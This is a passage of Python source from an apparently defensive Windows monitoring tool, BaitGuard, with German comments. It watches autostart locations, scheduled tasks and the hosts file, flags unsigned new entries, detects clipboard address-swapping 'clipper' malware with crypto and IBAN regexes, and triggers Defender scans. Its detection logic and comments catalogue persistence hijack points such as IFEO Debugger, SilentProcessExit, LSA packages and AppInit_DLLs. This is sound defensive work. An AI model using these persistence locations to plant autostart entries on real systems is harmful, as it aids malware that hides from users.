    m = (re.match(r'"([^"]+)"', cmd)
         or re.match(r"(.+?\.(?:exe|dll|sys|bat|cmd|ps1|vbs|js|jse|wsf|hta|scr|com|lnk))\b", cmd, re.I))
    return m.group(1) if m else cmd.split(" ")[0]


def trusted_target(path, system_ok=False):
    """Autostart-Ziel gueltig signiert und kein Skript-Programm? (Treiber stehen oft ohne Ordner drin.)
    system_ok: Datei in System32 & Co. reicht (Winlogon/LSA-Dateien sind katalog-signiert, is_signed sagt nein)."""
    if not path or os.path.basename(path).lower() in SCRIPT_HOSTS:
        return False
    return any(is_signed(c) or system_ok and os.path.isfile(c) and in_system_dir(c) for c in target_candidates(path))


def target_candidates(path):
    """Absolute Kandidaten fuer ein Autostart-Ziel (Treiber/LSA-Pakete stehen oft ohne Ordner drin)."""
    sr = os.environ.get("SystemRoot", "C:\\Windows")
    return [c for c in (path, os.path.join(sr, path), os.path.join(sr, "System32", path),
                        os.path.join(sr, "System32", "drivers", path)) if os.path.isabs(c)]


def new_entries(base, cur):
    """Eintraege, die neu sind oder deren Befehl sich geaendert hat."""
    return {k: v for k, v in cur.items() if base.get(k) != v}


def _task_command(path):
    mtime = os.path.getmtime(path)
    hit = _TASK_CACHE.get(path)
    if hit and hit[0] == mtime:
        return hit[1]
    with open(path, "rb") as f:
        raw = f.read()
    text = raw.decode("utf-16", "ignore") if raw[:2] in (b"\xff\xfe", b"\xfe\xff") else raw.decode("utf-8", "ignore")
    cmd = " ".join(f"{a} {b}".strip() for a, b in
                   re.findall(r"<Command>(.*?)</Command>(?:\s*<Arguments>(.*?)</Arguments>)?", text, re.S))
    _TASK_CACHE[path] = (mtime, cmd)
    return cmd


def autostart_snapshot():
    """Alle Orte, von denen Programme automatisch starten: Name -> Befehl."""
    import winreg
    snap = {}

    def values(hive, hname, sub, only=None, split=False):
        try:
            k = winreg.OpenKey(hive, sub)
        except OSError:
            return
        with k:
            i = 0
            while True:
                try:
                    name, val, _ = winreg.EnumValue(k, i)
                except OSError:
                    break
                i += 1
                if only is not None and name not in only:
                    continue
                if split:  # jedes Ziel einzeln, sonst versteckt sich "userinit.exe,C:\\boese.exe" hinter dem ersten
                    for t in slot_entries(val):
                        snap[f"{hname}\\{sub}\\{name}\\{t}"] = t
                elif val not in ("", None):
                    snap[f"{hname}\\{sub}\\{name}"] = str(val)

    def subkeys(sub):
        try:
            k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub)
        except OSError:
            return []
        with k:
            out, i = [], 0
            while True:
                try:
                    out.append(winreg.EnumKey(k, i))
                except OSError:
                    return out
                i += 1

    for hive, hname in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        for sub in RUN_KEYS:
            values(hive, hname, sub)
    for hive, hname in ((winreg.HKEY_CURRENT_USER, "HKCU"), (winreg.HKEY_LOCAL_MACHINE, "HKLM")):
        values(hive, hname, "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", {"Shell", "Userinit"}, True)
    values(winreg.HKEY_LOCAL_MACHINE, "HKLM", "SYSTEM\\CurrentControlSet\\Control\\Lsa",  # laedt DLLs in lsass
           {"Notification Packages", "Security Packages", "Authentication Packages"}, True)
    values(winreg.HKEY_LOCAL_MACHINE, "HKLM", "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
           {"AppInit_DLLs"})
    for ifeo in ("Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options",
                 "Software\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options"):
        for name in subkeys(ifeo):  # "Debugger" kapert den Start eines Programms
            values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{ifeo}\\{name}", {"Debugger"})
    spe = "Software\\Microsoft\\Windows NT\\CurrentVersion\\SilentProcessExit"
    for name in subkeys(spe):  # startet ein Programm, sobald ein anderes endet
        values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{spe}\\{name}", {"MonitorProcess"})
    svc = "SYSTEM\\CurrentControlSet\\Services"
    for name in subkeys(svc):
        values(winreg.HKEY_LOCAL_MACHINE, "HKLM", f"{svc}\\{name}", {"ImagePath"})
    for folder in (os.path.join(os.environ.get("APPDATA", ""), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
                   os.path.join(os.environ.get("ProgramData", ""), "Microsoft\\Windows\\Start Menu\\Programs\\StartUp")):
        if os.path.isdir(folder):
            for name in os.listdir(folder):
                if name.lower() != "desktop.ini":
                    snap[f"Autostart-Ordner\\{name}"] = os.path.join(folder, name)
    for dirpath, _dirs, files in os.walk(TASKS_DIR):
        for name in files:
            path = os.path.join(dirpath, name)
            try:
                snap[f"Aufgabe {path[len(TASKS_DIR):]}"] = _task_command(path)
            except OSError:
                pass
    try:  # hosts-Datei: leitet z. B. bank.de auf eine gefaelschte Seite um
        with open(HOSTS, encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = " ".join(line.split("#")[0].split())
                if line:
                    snap[f"hosts-Datei: {line}"] = ""
    except OSError:
        pass
    snap.pop("Aufgabe \\BaitGuard", None)
    return snap


def _safe_thread(fn):
    try:
        fn()
    except Exception as e:  # Zusatz-Waechter: Fehler nur protokollieren, die 30-s-Pruefung laeuft weiter
        log(f"{fn.__name__} fehlgeschlagen: {e!r}")


AUTOSTART_POKE = threading.Event()  # Windows meldet eine Aenderung: sofort pruefen statt erst nach 30 s


def autostart_notify():
    """Laesst sich von Windows wecken, sobald ein Run-Key oder Autostart-Ordner geaendert wird. Sonst koennte
    Malware den Eintrag erst beim Herunterfahren setzen und gleich nach dem Start loeschen (zwischen zwei Pruefungen)."""
    import win32api, win32con, win32event, win32file
    arm = []  # (Handle, Funktion zum erneuten Scharfschalten)
    for hive in (win32con.HKEY_CURRENT_USER, win32con.HKEY_LOCAL_MACHINE):
        for sub in RUN_KEYS:
            try:
                k = win32api.RegOpenKeyEx(hive, sub, 0, win32con.KEY_NOTIFY | win32con.KEY_WOW64_64KEY)
            except Exception:
                continue
            ev = win32event.CreateEvent(None, False, False, None)

            def rearm(k=k, ev=ev):
                win32api.RegNotifyChangeKeyValue(k, True, win32api.REG_NOTIFY_CHANGE_NAME | win32api.REG_NOTIFY_CHANGE_LAST_SET, ev, True)
            rearm()
            arm.append((ev, rearm, k))
    for folder in (os.path.join(os.environ.get("APPDATA", ""), "Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
                   os.path.join(os.environ.get("ProgramData", ""), "Microsoft\\Windows\\Start Menu\\Programs\\StartUp")):
        if os.path.isdir(folder):
            h = win32file.FindFirstChangeNotification(folder, False, win32con.FILE_NOTIFY_CHANGE_FILE_NAME | win32con.FILE_NOTIFY_CHANGE_LAST_WRITE)
            arm.append((h, lambda h=h: win32file.FindNextChangeNotification(h), None))
    while arm and not STOPPING.is_set():
        r = win32event.WaitForMultipleObjects([a[0] for a in arm], False, 5000)
        if win32event.WAIT_OBJECT_0 <= r < win32event.WAIT_OBJECT_0 + len(arm):
            arm[r - win32event.WAIT_OBJECT_0][1]()
            AUTOSTART_POKE.set()


def autostart_loop(watcher):
    """Alle 30 s: neue Autostart-Eintraege melden und das gestartete Programm von Defender pruefen."""
    base_file = os.path.join(APP_DIR, "autostart.json")
    try:
        with open(base_file, encoding="utf-8") as f:
            base = json.load(f)
    except (OSError, ValueError):
        base = None
    while not STOPPING.is_set():
        if not SETTINGS["guard_autostart"]:
            STOPPING.wait(30)
            continue
        try:
            cur = autostart_snapshot()
            if base is None:
                base = cur  # erster Lauf: Ist-Zustand merken, nichts melden
            else:
                new = new_entries(base, cur)
                if new:
                    base.update(new)
                    log("Neue Autostart-Eintraege: " + " | ".join(f"{k} = {v}" for k, v in new.items()))
                    # Spiele/Treiber/Updater mit gueltiger Signatur: nur Protokoll. Alarm nur fuer Unsigniertes.
                    bad = {k: v for k, v in new.items()
                           if not trusted_target(command_target(v), system_slot(k, v))}
                    if bad:
                        lines = [f"{k} = {v}" if v else k for k, v in list(bad.items())[:6]]
                        more = f"\n... und {len(bad) - 6} weitere (siehe Protokoll)" if len(bad) > 6 else ""
                        watcher.report("Autostart", "neu eingetragen (startet bei jedem PC-Start):\n"
                                       + "\n".join(lines) + more + "\nNicht verifiziert. Hast du gerade nichts "
                                       "installiert, ist das verdaechtig. Defender prueft die Dateien.")
                    for k, v in new.items():
                        target = command_target(v)
                        if defender_scan(target):
                            watcher.report(target, f"(Autostart {k}) ist Schadsoftware - Defender hat sie entfernt")
            with open(base_file, "w", encoding="utf-8") as f:
                json.dump(base, f)
        except Exception as e:
            log(f"Autostart-Pruefung fehlgeschlagen: {e!r}")
        if AUTOSTART_POKE.wait(30):  # geweckt: kurz warten, bis z. B. ein Installer fertig geschrieben hat
            STOPPING.wait(1)
        AUTOSTART_POKE.clear()


# ---------------------------------------------------------------- Zwischenablage-Waechter
# "Clipper": Malware ersetzt eine kopierte Krypto-Adresse/IBAN blitzschnell durch die des Diebs.

ADDRESS_PATTERNS = (
    ("Bitcoin", r"bc1[02-9ac-hj-np-z]{11,71}|[13][a-km-zA-HJ-NP-Z1-9]{25,34}"),
    ("Ethereum", r"0x[0-9a-fA-F]{40}"),
    ("Tron", r"T[1-9A-HJ-NP-Za-km-z]{33}"),
    ("Litecoin", r"ltc1[02-9ac-hj-np-z]{11,71}|[LM][a-km-zA-HJ-NP-Z1-9]{26,33}"),
    ("Monero", r"[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}"),
    ("Solana", r"[1-9A-HJ-NP-Za-km-z]{32,44}"),
    ("IBAN", r"[A-Z]{2}\d{2}[A-Z0-9]{11,30}"),
)


def address_kind(text):
    t = (text or "").strip()
    if len(t) > 130:
        return None
    for kind, pattern in ADDRESS_PATTERNS:
        if re.fullmatch(pattern, t.replace(" ", "") if kind == "IBAN" else t):
            return kind
    return None


def clipper_swap(old, new, seconds, user_input=True):
    """Wurde eine Adresse durch eine andere derselben Art ersetzt - sofort (1,5 s) oder ohne dass der Benutzer
    dazwischen Tastatur/Maus benutzt hat (bis 60 s)? Ohne Eingabe kann nur ein Programm kopiert haben;
    ein Dieb, der einfach 2 s wartet, wuerde sonst nicht auffallen."""
    kind = address_kind(old)
    if (kind and (seconds <= 1.5 or not user_input and seconds <= 60) and address_kind(new) == kind
            and old.strip() != new.strip()):
        return kind
    return None


def _clip_text():
    import win32clipboard
    for _ in range(20):
        try:
            win32clipboard.OpenClipboard()
        except Exception:
            time.sleep(0.005)
            continue
        try:
            if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
                return win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
            return None
        except Exception:
            return None
        finally:
            win32clipboard.CloseClipboard()
    return None


def clipboard_guard(watcher):
    import psutil
    import win32clipboard
    import win32process
    user32 = ctypes.windll.user32
    seq = user32.GetClipboardSequenceNumber()
    last, last_t = _clip_text(), time.time()

    def on_change():
        nonlocal seq, last, last_t
        s = user32.GetClipboardSequenceNumber()
        if s == seq:
            return  # z. B. unser eigenes Leeren
        seq = s
        if not SETTINGS["guard_clipboard"]:
            return
        text, now = _clip_text(), time.time()
        if text is None:
            return
        kind = clipper_swap(last or "", text, now - last_t, idle_seconds() < now - last_t)
        if kind:
            hwnd = user32.GetClipboardOwner()
            pid = win32process.GetWindowThreadProcessId(hwnd)[1] if hwnd else 0
            try:
                exe = psutil.Process(pid).exe() if pid else ""
            except psutil.Error:
                exe = ""
            # leeren statt zurueckschreiben: so wird nie eine falsche Adresse eingefuegt
            try:
                win32clipboard.OpenClipboard()
                win32clipboard.EmptyClipboard()
                win32clipboard.CloseClipboard()
            except Exception:
                pass
            seq = user32.GetClipboardSequenceNumber()
            what = (f"hat deine kopierte {kind}-Adresse gegen eine fremde ausgetauscht (Krypto-Dieb). "
                    "Zwischenablage geleert - kopiere die Adresse neu und pruefe sie")
            log(f"Zwischenablage: {kind} {last.strip()!r} -> {text.strip()!r}")
            if pid:
                watcher._act({"id": 0, "provider": "BaitGuard", "object": "Zwischenablage", "pid": pid,
                              "process": exe, "mask": 0, "failed": False, "time": None, "data": {}}, what, True)
            else:
                watcher.report("Zwischenablage", what)
            return
        last, last_t = text, now

    try:  # Windows meldet jede Aenderung selbst: kein Abfragen 100x pro Sekunde, der Thread schlaeft sonst ganz
        import win32api, win32con, win32gui

        def wndproc(hwnd, msg, wp, lp):
            if msg == 0x031D:  # WM_CLIPBOARDUPDATE
                try:
                    on_change()
                except Exception as e:  # ein Fehler darf den Waechter nicht beenden
                    log(f"Zwischenablage-Pruefung fehlgeschlagen: {e!r}")
                return 0
            return win32gui.DefWindowProc(hwnd, msg, wp, lp)

        wc = win32gui.WNDCLASS()
        wc.lpfnWndProc, wc.lpszClassName, wc.hInstance = wndproc, "BaitGuardClipboard", win32api.GetModuleHandle(None)
        win32gui.RegisterClass(wc)
        hwnd = win32gui.CreateWindow(wc.lpszClassName, "", 0, 0, 0, 0, 0, win32con.HWND_MESSAGE, 0, wc.hInstance, None)
        if not user32.AddClipboardFormatListener(hwnd):
            raise OSError("AddClipboardFormatListener")
        win32gui.PumpMessages()
    except Exception as e:
        log(f"Zwischenablage-Ereignisse nicht verfuegbar, frage stattdessen ab: {e!r}")
        while not STOPPING.is_set():
            time.sleep(0.01)
            try:
                on_change()
            except Exception as e2:
                log(f"Zwischenablage-Pruefung fehlgeschlagen: {e2!r}")


def guard_loop(watcher):
    """Alle 15 s: Koeder, deren Ueberwachung, Windows-Einstellung, Ereignisprotokoll-Dienst und
    Autostart pruefen und reparieren."""
    import psutil
    while not STOPPING.is_set():
        time.sleep(CHECK_SECONDS)
        with GUARD_LOCK:
            if STOPPING.is_set():
                return
            try:
                guard_pass(watcher, psutil)
            except Exception as e:
                log(f"Selbstpruefung fehlgeschlagen: {e!r}")


def sysmon_running(psutil):
    for name in ("Sysmon64", "Sysmon"):
        try:
            if psutil.win_service_get(name).status() == "running":
                return True
        except psutil.Error:
            pass
    return False


def guard_pass(watcher, psutil):
    state, problems = install_baits()
    watcher.update(state)
    if psutil.win_service_get("EventLog").status() != "running":
        problems.append(("Windows-Ereignisprotokoll-Dienst", "laeuft nicht - BaitGuard ist blind", True))
    if watcher.broken:  # Abo vom Ereignisprotokoll abgerissen: neu abonnieren, Luecke nachmelden
        watcher.broken = False
        since = datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(seconds=CHECK_SECONDS * 2)
        watcher.start()
        watcher.replay_since(since)
        problems.append(("Ueberwachung", "war kurz unterbrochen - neu verbunden", False))
    if not task_exists():
        set_autostart(True)
        problems.append(("BaitGuard-Autostart", "war geloescht - wieder eingerichtet", True))
    for name in check_foreign_edits((SETTINGS_FILE, ALLOWED)):
        problems.append((name, "wurde von aussen geaendert - zurueckgesetzt", True))
    if watcher.sysmon_sub:  # Admin-Malware stoppt/entfernt gern Sysmon: dann waere die Prozess-Ueberwachung blind
        alive = sysmon_running(psutil)
        if not alive and watcher.sysmon_alive:
            problems.append(("Sysmon", "laeuft nicht mehr - Prozess-Ueberwachung ist blind (Angriff?)", True))
        watcher.sysmon_alive = alive
    for problem in problems:
        watcher.report(*problem)
    for extra in (audit_real_stores, lambda w: idle_full_scan(w, psutil)):
        try:  # Zusatzpruefungen duerfen die Selbstpruefung nicht abbrechen
            extra(watcher)
        except Exception as e:
            log(f"Zusatzpruefung fehlgeschlagen: {e!r}")
    mark_seen(datetime.datetime.now(datetime.timezone.utc))


class _LastInput(ctypes.Structure):
    _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]


def idle_seconds():
    li = _LastInput(ctypes.sizeof(_LastInput), 0)
    if not ctypes.windll.user32.GetLastInputInfo(ctypes.byref(li)):
        return 0
    return ((ctypes.windll.kernel32.GetTickCount() - li.dwTime) & 0xFFFFFFFF) / 1000


def fullscreen_app():
    """Vollbild-Spiel/Praesentation im Vordergrund? Unklar -> ja (lieber nicht scannen)."""
    state = ctypes.c_int(0)
    if ctypes.windll.shell32.SHQueryUserNotificationState(ctypes.byref(state)) != 0:
        return True
    return state.value in (2, 3, 4)  # BUSY, D3D-Vollbild, Praesentation


def foreground_busy(psutil):
    """Rechnet das Fenster im Vordergrund (Spiel mit Controller, Video)? GetLastInputInfo sieht keine Gamepads."""
    pid = ctypes.c_ulong(0)
    ctypes.windll.user32.GetWindowThreadProcessId(ctypes.windll.user32.GetForegroundWindow(), ctypes.byref(pid))
    try:
        return bool(pid.value) and psutil.Process(pid.value).cpu_percent(interval=1) > 5
    except psutil.Error:
        return False


def last_full_scan():
    r = powershell("$t=(Get-MpComputerStatus -ErrorAction Stop).FullScanEndTime;"
                   "if ($t) { $t.ToUniversalTime().ToString('o') }", ("Defender",),
                   capture_output=True, text=True, check=True, timeout=120, creationflags=subprocess.CREATE_NO_WINDOW)
    out = r.stdout.strip()
    return datetime.datetime.fromisoformat(out[:26]).replace(tzinfo=datetime.timezone.utc) if out else None


def idle_full_scan(watcher, psutil):
    """Einmal im Monat ein Defender-Vollscan - nur wenn niemand am PC sitzt (Spiele sollen nicht ruckeln)."""
    if not SETTINGS["full_scan"]:
        return
    batt = psutil.sensors_battery()
    if (FULL_SCAN["running"] or not os.path.isfile(MPCMDRUN) or idle_seconds() < 900 or fullscreen_app()
            or batt is not None and not batt.power_plugged or foreground_busy(psutil)):
        return
    now = datetime.datetime.now(datetime.timezone.utc)
    if time.time() - FULL_SCAN["checked"] >= 3600:
        FULL_SCAN["checked"] = time.time()
        try:
            FULL_SCAN["last"] = last_full_scan()
        except (OSError, ValueError, subprocess.SubprocessError) as e:
            FULL_SCAN["last"] = now  # unbekannt: lieber nicht scannen, in einer Stunde neu fragen
            log(f"Defender-Status nicht lesbar: {e!r}")
    if full_scan_due(FULL_SCAN["last"], now, SETTINGS["full_scan_days"]):
        FULL_SCAN["running"] = True
        threading.Thread(target=run_full_scan, args=(watcher,), daemon=True).start()


def run_full_scan(watcher):
    import psutil
    log("Monatlicher Defender-Vollscan gestartet (PC ist unbenutzt)")
    try:
        p = subprocess.Popen([MPCMDRUN, "-Scan", "-ScanType", "2"], stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL, creationflags=subprocess.CREATE_NO_WINDOW)
        while p.poll() is None and not STOPPING.wait(5):
            if idle_seconds() < 60 or fullscreen_app() or foreground_busy(psutil):  # Benutzer ist zurueck: PC nicht ausbremsen
                subprocess.run([MPCMDRUN, "-Scan", "-Cancel"], capture_output=True,
                               creationflags=subprocess.CREATE_NO_WINDOW)
                log("Defender-Vollscan abgebrochen - PC wird wieder benutzt, naechster Versuch im Leerlauf")
                return
        if p.returncode == 2:
            watcher.report("Defender-Vollscan", "hat Schadsoftware gefunden und entfernt - Details in "
                                                "Windows-Sicherheit > Schutzverlauf")
        else:
            log(f"Defender-Vollscan beendet (Code {p.returncode})")
        FULL_SCAN["last"] = datetime.datetime.now(datetime.timezone.utc)  # auch bei Fehler: erst in 30 Tagen wieder
    finally:
        FULL_SCAN["running"] = False


# ---------------------------------------------------------------- Oberflaeche

BG, CARD, FG, MUTED, RED, GREEN = "#0f1115", "#1a1d24", "#e8eaf0", "#8a90a0", "#ff4d5e", "#3ddc84"


def other_instance_running():
    """Laeuft wirklich ein anderes BaitGuard? (Den Mutex koennte auch Malware angelegt haben.)"""
    import psutil
    me = os.getpid()
    exes = {os.path.normcase(sys.executable), os.path.normcase(OWN_EXE)}  # auch: Kopie aus dist_new gestartet
    for p in psutil.process_iter(["exe", "pid", "create_time"]):
        if p.info["pid"] != me and p.info["exe"] and os.path.normcase(p.info["exe"]) in exes:
            if not getattr(sys, "frozen", False):
                try:  # Entwicklungsmodus: nur python-Prozesse mit diesem Skript zaehlen
                    if not any(a.endswith("baitguard.py") for a in p.cmdline()):
                        continue
                except psutil.Error:
                    continue
            # Angehaltenes/haengendes BaitGuard (z. B. per Admin suspendiert): tickt nicht mehr -> ersetzen.
            # Nur im fertigen Build und erst, wenn der andere Prozess laenger als HEARTBEAT_STALE laeuft
            # (sonst wuerde die Minuten-Aufgabe eine gerade startende Instanz abschiessen = Flattern).
            if (getattr(sys, "frozen", False) and not heartbeat_fresh()
                    and time.time() - (p.info["create_time"] or 0) > HEARTBEAT_STALE):
                try:
                    p.kill()
                    log(f"Haengende/angehaltene Instanz (PID {p.info['pid']}) ersetzt - Schutz uebernimmt diese Instanz")
                    continue
                except psutil.Error:
                    pass
            return True
    return False


def msgbox(text, flags=0x10):
    """Windows-Meldung (immer im Vordergrund). 0x10 = Fehler, 0x40 = Info."""
    return ctypes.windll.user32.MessageBoxW(None, text, "BaitGuard", flags | 0x40000)


WIN_LANG = {0x07: "de", 0x09: "en", 0x0A: "es", 0x0C: "fr", 0x10: "it", 0x13: "nl", 0x16: "pt", 0x15: "pl", 0x1F: "tr", 0x19: "ru"}


def ui_lang():
    """Sprache von Windows, wenn BaitGuard sie kann, sonst Englisch."""
    return WIN_LANG.get(ctypes.windll.kernel32.GetUserDefaultUILanguage() & 0x3FF, "en")


def cur_lang():
    """Gewaehlte Sprache, bei "auto" die von Windows."""
    return SETTINGS["language"] if SETTINGS["language"] != "auto" else ui_lang()


WEEKLY_HITS = ("EINGEFROREN", "BEENDET", "MANIPULATION", "nur gewarnt", "nachgemeldet", "Explorer neu gestartet")


def weekly_summary(lines, now):
    """(harmlose Zugriffe, Treffer) der letzten 7 Tage aus den events.log-Zeilen."""
    since = now - datetime.timedelta(days=7)
    infos = hits = 0
    for line in lines:
        try:
            t = datetime.datetime.strptime(line[:19], "%Y-%m-%d %H:%M:%S")
        except ValueError:
            continue
        if t < since:
            continue
        rest = line[21:]
        if rest.startswith(("Info:", "INFO:")):
            infos += 1
        elif rest.startswith(WEEKLY_HITS):
            hits += 1
    return infos, hits


def weekly_due(now):
    """Ist ein Wochenbericht faellig? Erster Aufruf: nur Startzeit merken (erster Bericht in 7 Tagen)."""
    try:
        with open(WEEKLY) as f:
            last = datetime.datetime.fromisoformat(f.read().strip())
        if now - last < datetime.timedelta(days=7):
            return False
    except (OSError, ValueError):
        last = None
    with open(WEEKLY, "w") as f:
        f.write(now.isoformat())
    return last is not None


# ---------------------------------------------------------------- Fenster ohne Windows-Titelleiste
_KEEP = []  # Rueckruf-Funktionen duerfen nie vom Speicher-Aufraeumer geloescht werden (sonst Absturz)
def _cloak(win, on):
    """DWM-Tarnung: Fenster existiert und WebView2 zeichnet, aber man sieht es nicht (kein schwarzes Aufblitzen)."""
    h = ctypes.c_void_p(win.native.Handle.ToInt64())
    dwm = ctypes.windll.dwmapi
    dwm.DwmSetWindowAttribute(h, 3, ctypes.byref(ctypes.c_int(1)), 4)  # ohne Ein-/Ausblend-Animation
    dwm.DwmSetWindowAttribute(h, 13, ctypes.byref(ctypes.c_int(1 if on else 0)), 4)  # DWMWA_CLOAK


def taskbar_button(win, on):
    """Taskleisten-Knopf eines sichtbaren (nur getarnten) Fensters entfernen/zurueckholen: Tarnung allein laesst ihn stehen."""
    ole = ctypes.windll.ole32
    ole.CoInitialize(None)
    clsid, iid, obj = (ctypes.c_byte * 16)(), (ctypes.c_byte * 16)(), ctypes.c_void_p()
    ole.CLSIDFromString("{56FDF344-FD6D-11d0-958A-006097C9A090}", clsid)  # CLSID_TaskbarList
    ole.CLSIDFromString("{56FDF342-FD6D-11d0-958A-006097C9A090}", iid)  # IID_ITaskbarList
    if ole.CoCreateInstance(clsid, None, 1, iid, ctypes.byref(obj)) != 0:
        raise OSError("TaskbarList nicht verfuegbar")
    vt = ctypes.cast(ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0], ctypes.POINTER(ctypes.c_void_p))
    call = lambda i, *a: ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_void_p, *[ctypes.c_void_p] * len(a))(vt[i])(obj, *a)
    try:
        call(3)  # HrInit
        call(4 if on else 5, ctypes.c_void_p(win.native.Handle.ToInt64()))  # AddTab / DeleteTab
    finally:
        call(2)  # Release


def park(win, on):
    """Dashboard verstecken/zeigen per DWM-Tarnung statt hide(): WebView2 behaelt sein fertig gemaltes Bild und ist
    beim Oeffnen sofort da (nach hide() war es ~1 s schwarz). Die Seite pausiert dabei selbst (window.__bgPause)."""
    _cloak(win, on)
    try:
        taskbar_button(win, not on)
    except Exception as e:
        log(f"Taskleisten-Knopf nicht umgeschaltet: {e!r}")


def pass_focus(win):
    """Getarntes Fenster darf den Tastatur-Fokus nicht behalten: an das naechste sichtbare Fenster abgeben."""
    u = ctypes.WinDLL("user32")
    u.GetForegroundWindow.restype = u.GetWindow.restype = ctypes.c_void_p
    u.GetWindow.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    u.IsWindowVisible.argtypes = u.IsIconic.argtypes = u.GetWindowTextLengthW.argtypes = [ctypes.c_void_p]
    u.SetForegroundWindow.argtypes = [ctypes.c_void_p]
    me = win.native.Handle.ToInt64()
    if u.GetForegroundWindow() != me:
        return
    h = me
    for _ in range(500):
        h = u.GetWindow(h, 2)  # GW_HWNDNEXT
        if not h:
            break
        cloaked = ctypes.c_int(0)
        ctypes.windll.dwmapi.DwmGetWindowAttribute(ctypes.c_void_p(h), 14, ctypes.byref(cloaked), 4)  # DWMWA_CLOAKED
        if (u.IsWindowVisible(h) and not u.IsIconic(h) and not cloaked.value and u.GetWindowTextLengthW(h)
                and not u.GetWindow(h, 4)):  # GW_OWNER: keine Unterfenster/Tooltips
            u.SetForegroundWindow(h)
            break


def show_cloaked(win, fallback):
    """Fenster (mit hidden=True erzeugt) getarnt oeffnen; bring_in zeigt es, sobald der Inhalt gezeichnet ist.
    Versteckt zeichnet WebView2 nichts, ungetarnt waere es ~1 s schwarz. fallback: spaetestens dann zeigen."""
    def run():
        for _ in range(6000):  # kalter Start der .exe (Laden von .NET) kann viele Sekunden dauern
            if win.native is not None:
                break
            time.sleep(0.01)
        try:
            _cloak(win, True)
        except Exception as e:
            log(f"Fenster nicht getarnt: {e!r}")
        try:
            win.show()  # versteckt laedt WebView2 die Seite nie: ohne show() wartet alles ewig
        except Exception as e:
            log(f"Fenster nicht gezeigt: {e!r}")
        time.sleep(fallback)
        bring_in(win)  # Sicherheitsnetz: ein Alarm muss erscheinen, auch wenn die Seite sich nie fertig meldet
    threading.Thread(target=run, daemon=True).start()


def bring_in(win):
    try:
        if win.native is not None:
            _cloak(win, False)
    except Exception as e:
        log(f"Fenster nicht enttarnt: {e!r}")


def resizable_frameless(win):
    """Fenster ohne Windows-Leiste (die Seite zeichnet sie selbst im Design), aber mit Ziehen am Rand, Maximieren
    und Andocken: Rahmen-Stil wieder an, das graue obere Rahmenband per WM_NCCALCSIZE entfernen."""
    import ctypes.wintypes as wt

    class NCCALC(ctypes.Structure):
        _fields_ = [("rgrc", wt.RECT * 3), ("lppos", ctypes.c_void_p)]

    def apply():
        try:
            u = ctypes.WinDLL("user32", use_last_error=True)  # eigene Funktionsobjekte: andere Aufrufe bleiben unberuehrt
            u.GetWindowLongPtrW.restype = u.SetWindowLongPtrW.restype = ctypes.c_ssize_t
            u.GetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int]
            u.SetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_ssize_t]
            u.CallWindowProcW.restype = ctypes.c_ssize_t
            u.CallWindowProcW.argtypes = [ctypes.c_ssize_t, ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t]
            u.SetWindowPos.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int,
                                       ctypes.c_int, ctypes.c_uint]
            u.IsZoomed.argtypes = [ctypes.c_void_p]
            hwnd = win.native.Handle.ToInt64()
            old = u.GetWindowLongPtrW(hwnd, -4)  # GWLP_WNDPROC

            def proc(h, msg, wp, lp):
                try:
                    if msg == 0x83 and wp:  # WM_NCCALCSIZE: Fensterflaeche = Seitenflaeche, oben kein Band
                        p = ctypes.cast(lp, ctypes.POINTER(NCCALC)).contents
                        top = p.rgrc[0].top
                        r = u.CallWindowProcW(old, h, msg, wp, lp)
                        if not u.IsZoomed(h):  # maximiert rechnet Windows den Bildschirmrand selbst heraus
                            p.rgrc[0].top = top
                        return r
                except Exception:
                    pass
                return u.CallWindowProcW(old, h, msg, wp, lp)

            WNDPROC = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t)
            cb = WNDPROC(proc)
            _KEEP.append(cb)
            style = u.GetWindowLongPtrW(hwnd, -16)  # GWL_STYLE: + THICKFRAME | MAXIMIZEBOX | MINIMIZEBOX
            u.SetWindowLongPtrW(hwnd, -16, style | 0x40000 | 0x10000 | 0x20000)
            u.SetWindowLongPtrW(hwnd, -4, ctypes.cast(cb, ctypes.c_void_p).value)
            u.SetWindowPos(hwnd, None, 0, 0, 0, 0, 0x27)  # NOMOVE | NOSIZE | NOZORDER | FRAMECHANGED
            ctypes.windll.dwmapi.DwmSetWindowAttribute(ctypes.c_void_p(hwnd), 3, ctypes.byref(ctypes.c_int(1)), 4)  # kein Ein-/Ausblend-Effekt beim Oeffnen
        except Exception as e:
            log(f"Fensterrahmen nicht angepasst: {e!r}")
    win.events.loaded += apply


# ---------------------------------------------------------------- Update-Fenster (statt schwarzem CMD-Fenster)
# Reihenfolge: Titel, Schutz beenden, Dateien ersetzen, Ueberwachung aktualisieren, starten, fertig, Fehler, Schliessen
UPDATER_TEXT = {
    "en": ("Updating BaitGuard", "Stopping protection", "Replacing files", "Updating monitoring", "Starting BaitGuard",
           "Done - BaitGuard is running", "Update failed", "Close"),
    "de": ("BaitGuard wird aktualisiert", "Schutz wird beendet", "Dateien werden ersetzt", "Überwachung wird aktualisiert",
